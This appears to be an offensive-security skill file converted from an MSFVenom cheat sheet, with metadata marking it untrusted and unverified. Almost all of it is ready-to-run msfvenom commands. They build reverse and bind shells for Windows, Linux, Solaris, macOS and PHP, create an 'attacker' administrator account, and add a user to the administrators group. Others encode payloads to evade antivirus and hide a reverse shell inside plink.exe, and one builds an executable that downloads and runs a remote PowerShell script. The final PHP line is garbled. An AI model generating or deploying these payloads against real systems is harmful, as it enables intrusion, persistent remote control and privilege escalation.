---
id: challenge-msfvenom-cheatsheet-118bc4
name: MSFVenom - CheatSheet
description: msfvenom -p -e -f -i LHOST= One can also use the -a to specify the architecture or the --platform
category: web
triggers: [msfvenom - cheatsheet, path_traversal, unknown, msfvenom, cheatsheet]
tools: [python]
artifacts: [.elf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-bb3911d0167b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# MSFVenom - CheatSheet

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-bb3911d0167b.json` (`TECH-312FF18D14A14727`)
**Source validation:** `imported`

## When to use

- MSFVenom - CheatSheet
- path_traversal
- Unknown

## Steps

### 1. **Reverse Shell**

{% code overflow="wrap" %}

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > reverse.exe
```

### 2. Bind Shell

{% code overflow="wrap" %}

```bash
msfvenom -p windows/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f exe > bind.exe
```

### 3. Create User

{% code overflow="wrap" %}

```bash
msfvenom -p windows/adduser USER=attacker PASS=attacker@123 -f exe > adduser.exe
```

### 4. CMD Shell

{% code overflow="wrap" %}

```bash
msfvenom -p windows/shell/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > prompt.exe
```

### 5. **Execute Command**

{% code overflow="wrap" %}

```bash
msfvenom -a x86 --platform Windows -p windows/exec CMD="powershell \"IEX(New-Object Net.webClient).downloadString('http://IP/nishang.ps1')\"" -f exe > pay.exe
msfvenom -a x86 --platform Windows -p windows/exec CMD="net localgroup administrators shaun /add" -f exe > pay.exe
```

### 6. Encoder

{% code overflow="wrap" %}

```bash
msfvenom -p windows/meterpreter/reverse_tcp -e shikata_ga_nai -i 3 -f exe > encoded.exe
```

### 7. Embedded inside executable

{% code overflow="wrap" %}

```bash
msfvenom -p windows/shell_reverse_tcp LHOST= LPORT= -x /usr/share/windows-binaries/plink.exe -f exe -o plinkmeter.exe
```

### 8. Reverse Shell

{% code overflow="wrap" %}

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f elf > reverse.elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf
```

### 9. SunOS (Solaris)

{% code overflow="wrap" %}

```bash
msfvenom --platform=solaris --payload=solaris/x86/shell_reverse_tcp LHOST=(ATTACKER IP) LPORT=(ATTACKER PORT) -f elf -e x86/shikata_ga_nai -b '\x00' > solshell.elf
```

### 10. **Reverse Shell:**

{% code overflow="wrap" %}

```bash
msfvenom -p osx/x86/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f macho > reverse.macho
```

### 11. **Bind Shell**

{% code overflow="wrap" %}

```bash
msfvenom -p osx/x86/shell_bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f macho > bind.macho
```

### 12. Reverse shel**l**

{% code overflow="wrap" %}

```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST= LPORT= -f raw > shell.php
cat shell.php | pbcopy && echo ' shell.php && pbpaste >> shell.php
```

## Placeholders to review

`LHOST`, `LPORT`, `RHOST`, `PASS`, `CMD`, `IEX`, `PORT`, `ATTACKER`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
